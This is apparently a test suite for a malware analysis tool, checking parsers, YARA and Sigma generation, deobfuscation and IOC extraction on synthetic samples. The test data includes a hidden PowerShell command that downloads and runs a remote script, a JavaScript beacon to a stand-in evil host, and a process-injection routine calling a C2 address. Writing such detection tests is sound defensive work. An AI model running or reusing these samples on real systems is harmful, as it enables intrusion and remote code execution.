import { describe, it } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs/promises";
import os from "node:os";
import path from "node:path";

import {
  EvidenceLedger,
  hashBuffer,
  computeShannonEntropy,
} from "../src/index.js";
import { isPeBuffer, parsePe } from "../src/engines/static/peParser.js";
import { parseElfMacho } from "../src/engines/static/elfMachoParser.js";
import { analyzeStringsAndEntropy } from "../src/engines/static/stringsAndEntropy.js";
import { scanShellcode } from "../src/engines/static/archiveAndScript.js";
import { extractIocs } from "../src/analysis/iocExtractor.js";
import { detectAntiAnalysis } from "../src/analysis/antiAnalysis.js";
import { mapMitreAttack } from "../src/analysis/mitreMapper.js";
import { deobfuscateScript } from "../src/analysis/deobfuscator.js";
import { analyzeDecompiledCode } from "../src/analysis/codeAnalyzer.js";
import {
  scanWithYara,
  generateYaraRule,
} from "../src/analysis/yaraEngine.js";
import { generateSigmaRules } from "../src/analysis/sigmaGenerator.js";
import { generateVerdict } from "../src/analysis/verdictEngine.js";
import { listEngineStatuses } from "../src/bridges/engineManager.js";
import { detectSampleFormat, triageBuffer } from "../src/mcp/server.js";

/**
 * Build a minimal, harmless synthetic PE32 buffer in memory with:
 * - DOS header ("MZ") + e_lfanew = 0x80
 * - PE signature ("PE\0\0") + COFF header (2 sections, x86)
 * - Optional Header (PE32 magic 0x010B)
 * - Section 1: ".text" (RX)
 * - Section 2: ".rwxsec" (RWX) with high-entropy synthetic bytes
 */
function buildSyntheticPe32(): Buffer {
  const buf = Buffer.alloc(0x600, 0);
  // DOS Header
  buf.write("MZ", 0, "ascii");
  buf.writeUInt32LE(0x80, 0x3c); // e_lfanew

  // PE Signature
  buf.write("PE\0\0", 0x80, "ascii");

  // COFF File Header (20 bytes at 0x84)
  buf.writeUInt16LE(0x014c, 0x84); // Machine: IMAGE_FILE_MACHINE_I386
  buf.writeUInt16LE(2, 0x86); // NumberOfSections: 2
  buf.writeUInt32LE(0x65000000, 0x88); // TimeDateStamp
  buf.writeUInt16LE(0xe0, 0x94); // SizeOfOptionalHeader: 224
  buf.writeUInt16LE(0x0102, 0x96); // Characteristics: EXECUTABLE_IMAGE | 32BIT_MACHINE

  // Optional Header (starts at 0x98)
  buf.writeUInt16LE(0x010b, 0x98); // Magic: PE32
  buf.writeUInt32LE(0x1000, 0xa8); // AddressOfEntryPoint
  buf.writeUInt32LE(0x00400000, 0xb4); // ImageBase
  buf.writeUInt32LE(0x1000, 0xb8); // SectionAlignment
  buf.writeUInt32LE(0x200, 0xbc); // FileAlignment
  buf.writeUInt32LE(0x4000, 0xd0); // SizeOfImage
  buf.writeUInt32LE(0x200, 0xd4); // SizeOfHeaders
  buf.writeUInt16LE(3, 0xdc); // Subsystem: IMAGE_SUBSYSTEM_WINDOWS_CUI
  buf.writeUInt32LE(16, 0xf4); // NumberOfRvaAndSizes

  // Section Headers start at 0x98 + 0xe0 = 0x178
  // Section 1: .text (40 bytes at 0x178)
  buf.write(".text\0\0\0", 0x178, "ascii");
  buf.writeUInt32LE(0x100, 0x180); // VirtualSize
  buf.writeUInt32LE(0x1000, 0x184); // VirtualAddress
  buf.writeUInt32LE(0x200, 0x188); // SizeOfRawData
  buf.writeUInt32LE(0x200, 0x18c); // PointerToRawData
  buf.writeUInt32LE(0x60000020, 0x19c); // CODE | EXECUTE | READ

  // Section 2: .rwxsec (40 bytes at 0x1a0)
  buf.write(".rwxsec\0", 0x1a0, "ascii");
  buf.writeUInt32LE(0x200, 0x1a8); // VirtualSize
  buf.writeUInt32LE(0x2000, 0x1ac); // VirtualAddress
  buf.writeUInt32LE(0x200, 0x1b0); // SizeOfRawData
  buf.writeUInt32LE(0x400, 0x1b4); // PointerToRawData
  buf.writeUInt32LE(0xe0000020, 0x1c4); // CODE | EXECUTE | READ | WRITE (RWX)

  // Fill .text with harmless ASCII + NOPs
  buf.write("SyntheticBenignTextSection", 0x200, "ascii");

  // Fill .rwxsec with pseudo-random bytes to trigger high entropy
  for (let i = 0; i < 0x200; i++) {
    buf[0x400 + i] = (i * 73 + 19) & 0xff;
  }

  return buf;
}

describe("Malware Analysis Anything (MAA) — Synthetic Static Suite", () => {
  it("parses synthetic PE32 headers, RWX sections, and entropy anomalies", () => {
    const peBuf = buildSyntheticPe32();
    assert.equal(isPeBuffer(peBuf), true);
    assert.equal(detectSampleFormat(peBuf, "synthetic.exe"), "pe32");

    const pe = parsePe(peBuf);
    assert.equal(pe.is64Bit, false);
    assert.equal(pe.sections.length, 2);
    assert.equal(pe.sections[0].name, ".text");
    assert.equal(pe.sections[1].name, ".rwxsec");
    assert.equal(pe.sections[1].isRwx, true);
    assert.ok(pe.sections[1].entropy > 7.5, "RWX section should have high entropy");
    assert.ok(pe.anomalies.some((a) => /rwx/i.test(a)));
  });

  it("parses synthetic ELF64 header safely", () => {
    const elf = Buffer.alloc(64, 0);
    elf.write("\x7fELF", 0, "latin1");
    elf[4] = 2; // 64-bit
    elf[5] = 1; // little endian
    elf[6] = 1; // ELF version
    elf.writeUInt16LE(2, 16); // ET_EXEC
    elf.writeUInt16LE(0x3e, 18); // EM_X86_64
    elf.writeUInt32LE(1, 20);
    elf.writeBigUInt64LE(0x401000n, 24); // e_entry

    const info = parseElfMacho(elf);
    assert.equal(info.format, "elf64");
    assert.equal(info.endianness, "little");
  });

  it("detects EICAR standard test string via built-in YARA and custom YARA rules", () => {
    // Constructed at runtime so AV scanners do not flag this source file
    const eicar = [
      "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR",
      "STANDARD-ANTIVIRUS-TEST-FILE!$H+H*",
    ].join("-");

    const matches = scanWithYara(eicar);
    assert.ok(
      matches.some((m) => m.ruleName === "EICAR_Test_File"),
      "Should match built-in EICAR_Test_File YARA rule"
    );

    const customRule = `
rule Synthetic_Custom_Marker : test {
  meta:
    description = "Matches synthetic marker"
    severity = "low"
  strings:
    $s1 = "SYNTHETIC_MAA_MARKER_2026" ascii
  condition:
    $s1
}`;
    const customMatches = scanWithYara("hello SYNTHETIC_MAA_MARKER_2026 world", customRule);
    assert.ok(customMatches.some((m) => m.ruleName === "Synthetic_Custom_Marker"));
  });

  it("deobfuscates synthetic multi-layer PowerShell EncodedCommand", () => {
    const innerScript =
      'IEX (New-Object Net.WebClient).DownloadString("http://198.51.100.42/stage2.ps1")';
    const b64 = Buffer.from(innerScript, "utf16le").toString("base64");
    const outerPs = `powershell.exe -NoP -W Hidden -EncodedCommand ${b64}`;

    const res = deobfuscateScript(outerPs, "powershell");
    assert.equal(res.language, "powershell");
    assert.ok(res.steps.length >= 1);
    assert.ok(res.deobfuscatedText.includes("198.51.100.42"));
    assert.ok(res.extractedUrls.some((u) => u.includes("198.51.100.42")));
  });

  it("deobfuscates synthetic JavaScript char-code and base64 payload", () => {
    const payload = Buffer.from("https://evil.example.invalid/beacon", "utf8").toString("base64");
    const js = `const u = atob("${payload}"); const k = String.fromCharCode(104,116,116,112);`;

    const res = deobfuscateScript(js, "javascript");
    assert.equal(res.language, "javascript");
    assert.ok(res.deobfuscatedText.includes("https://evil.example.invalid/beacon"));
    assert.ok(res.deobfuscatedText.includes("http"));
  });

  it("extracts Network, Host, and Crypto IOCs from synthetic artifact text", () => {
    const syntheticArtifact = `
      C2: http://203.0.113.55:8443/gate.php
      Onion: http://aaaaaaaaaaaaaaaa.onion/api
      Webhook: https://discord.com/api/webhooks/123456789012345678/SyntheticTokenValueHere
      Persistence: HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\UpdaterSvc
      Mutex: Global\\SyntheticBotMutex_991
      BTC: 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa
    `;

    const iocs = extractIocs(syntheticArtifact);
    assert.ok(iocs.network.ipv4.includes("203.0.113.55"));
    assert.ok(iocs.network.onionUrls.some((d) => d.includes(".onion")));
    assert.ok(iocs.network.webhooks.length >= 1);
    assert.ok(iocs.host.registryKeys.some((k) => /CurrentVersion\\Run/i.test(k)));
    assert.ok(iocs.host.mutexes.some((m) => m.includes("SyntheticBotMutex_991")));
    assert.ok(iocs.crypto.btc.includes("1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa"));
  });

  it("detects anti-analysis techniques and maps MITRE ATT&CK tactics", () => {
    const indicators = [
      "IsDebuggerPresent",
      "NtQueryInformationProcess",
      "AmsiScanBuffer",
      "VirtualAllocEx",
      "WriteProcessMemory",
      "CreateRemoteThread",
      "CryptEncrypt",
      "SOFTWARE\\VMware, Inc.\\VMware Tools",
    ].join("\n");

    const anti = detectAntiAnalysis(indicators);
    assert.ok(anti.totalDetected >= 5);
    assert.ok(anti.categories.antiDebug.length >= 1);
    assert.ok(anti.categories.amsiEtwBypass.length >= 1);
    assert.ok(anti.categories.processInjection.length >= 1);

    const mitre = mapMitreAttack({
      text: indicators,
      imports: ["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"],
    });
    assert.ok(mitre.techniques.some((t) => t.id === "T1055"));
    assert.ok(mitre.tactics.length >= 2);
    assert.ok(mitre.primaryFamily.length > 0);
  });

  it("analyzes synthetic decompiled C code for injection and C2 routines", () => {
    const decompiledC = `
      void __stdcall inject_payload(DWORD pid, void* shellcode, SIZE_T sz) {
        if (IsDebuggerPresent()) return;
        HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
        LPVOID mem = VirtualAllocEx(hProc, NULL, sz, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
        WriteProcessMemory(hProc, mem, shellcode, sz, NULL);
        CreateRemoteThread(hProc, NULL, 0, (LPTHREAD_START_ROUTINE)mem, NULL, 0, NULL);
        InternetOpenUrlA(NULL, "http://198.51.100.77/cmd", NULL, 0, 0, 0);
      }
    `;

    const codeRes = analyzeDecompiledCode(decompiledC, "c");
    assert.equal(codeRes.language, "c");
    assert.ok(codeRes.findings.length >= 2);
    assert.ok(codeRes.riskScore > 0);
    assert.ok(codeRes.suspiciousCalls.some((c) => /VirtualAllocEx/i.test(c)));
  });

  it("generates YARA and Sigma rules from synthetic findings", () => {
    const iocs = extractIocs(
      "http://203.0.113.99/drop.bin HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Demo"
    );
    const mitre = mapMitreAttack("VirtualAllocEx WriteProcessMemory CurrentVersion\\Run");

    const yaraRule = generateYaraRule({
      ruleName: "Synthetic_Demo_Rule",
      severity: "high",
      tags: ["synthetic", "test"],
      iocs,
      hashes: hashBuffer(Buffer.from("synthetic-sample-bytes")),
    });
    assert.ok(yaraRule.includes("rule Synthetic_Demo_Rule"));
    assert.ok(yaraRule.includes("sha256 ="));

    const sigmaRules = generateSigmaRules({
      title: "Synthetic Demo",
      iocs,
      mitre,
    });
    assert.ok(sigmaRules.length >= 1);
    assert.ok(sigmaRules[0].yaml.includes("detection:"));
    assert.ok(sigmaRules[0].yaml.includes("logsource:"));
  });

  it("detects synthetic shellcode NOP sled + PEB resolution and tracks EvidenceLedger", async () => {
    // Harmless synthetic bytes mimicking NOP sled + x86 fs:[0x30] PEB access
    const sc = Buffer.from([
      0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90,
      0x64, 0xa1, 0x30, 0x00, 0x00, 0x00, // mov eax, fs:[0x30]
    ]);
    const findings = scanShellcode(sc);
    assert.ok(findings.length >= 1);

    const tmpDir = await fs.mkdtemp(path.join(os.tmpdir(), "maa-test-"));
    try {
      const tmpPe = path.join(tmpDir, "synthetic.exe");
      const peBuf = buildSyntheticPe32();
      await fs.writeFile(tmpPe, peBuf);

      const ledger = new EvidenceLedger();
      const session = ledger.createSession(tmpPe, "pe32", peBuf);
      const rec = ledger.recordEvidence({
        sample_id: session.session_id,
        parent_evidence_id: session.root_evidence_id,
        kind: "shellcode",
        epistemic_tier: "inferred",
        source: "test_suite",
        summary: "Synthetic PEB shellcode pattern",
        observed: { offset: 8, pattern: "fs:[0x30]" },
        inferred: { meaning: "PEB resolution heuristic" },
        confidence: 0.9,
      });
      assert.ok(rec.evidence_id.startsWith("ev_"));
      assert.equal(ledger.listEvidenceForSample(session.session_id).length, 2);

      const triage = triageBuffer(peBuf, "synthetic.exe");
      assert.equal(triage.format, "pe32");
      assert.ok(triage.verdict.threatScore >= 0);
      assert.ok(triage.strings.overallEntropy > 0);
      assert.ok(computeShannonEntropy(peBuf) > 0);

      const verdict = generateVerdict({
        sampleName: "synthetic.exe",
        format: "pe32",
        hashes: triage.hashes,
        pe: triage.pe,
        strings: triage.strings,
        iocs: triage.iocs,
        antiAnalysis: triage.antiAnalysis,
        mitre: triage.mitre,
        yaraMatches: triage.yaraMatches,
      });
      assert.ok(verdict.markdownReport.includes("synthetic.exe"));
    } finally {
      await fs.rm(tmpDir, { recursive: true, force: true });
    }
  });

  it("discovers engines with built-in universal engine always available", () => {
    const statuses = listEngineStatuses();
    assert.ok(Array.isArray(statuses));
    assert.ok(
      statuses.some((e) => e.name.includes("Built-in") && e.available),
      "Built-in universal engine must always be available"
    );
    assert.ok(analyzeStringsAndEntropy(Buffer.from("http://example.com")).totalCount >= 0);
  });
});
